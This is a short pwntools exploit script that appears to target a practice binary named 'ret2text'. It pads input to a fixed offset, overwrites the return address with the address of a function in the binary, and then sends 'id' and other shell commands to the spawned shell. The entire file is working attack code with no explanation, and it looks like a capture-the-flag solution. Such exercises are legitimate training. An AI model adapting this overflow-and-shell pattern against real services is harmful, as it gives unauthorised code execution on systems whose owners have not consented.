from pwn import *

context.update(arch="i386", os="linux", log_level="info")

BIN = "../bin/ret2text"
OFFSET = 0x4c
SECURE = 0x08049186
def main():
    p = process(BIN)
    p.recvuntil(b"name:")
    payload = b"A" * OFFSET + p32(SECURE)
    log.info("payload = %d bytes, ret -> %#x", len(payload), SECURE)
    p.sendline(payload)
    p.recvuntil(b"done.")
    p.sendline(b"id; echo PWNED_RET2TEXT; exit")
    print(p.recvall(timeout=3).decode("latin-1"))
if __name__ == "__main__":
    main()
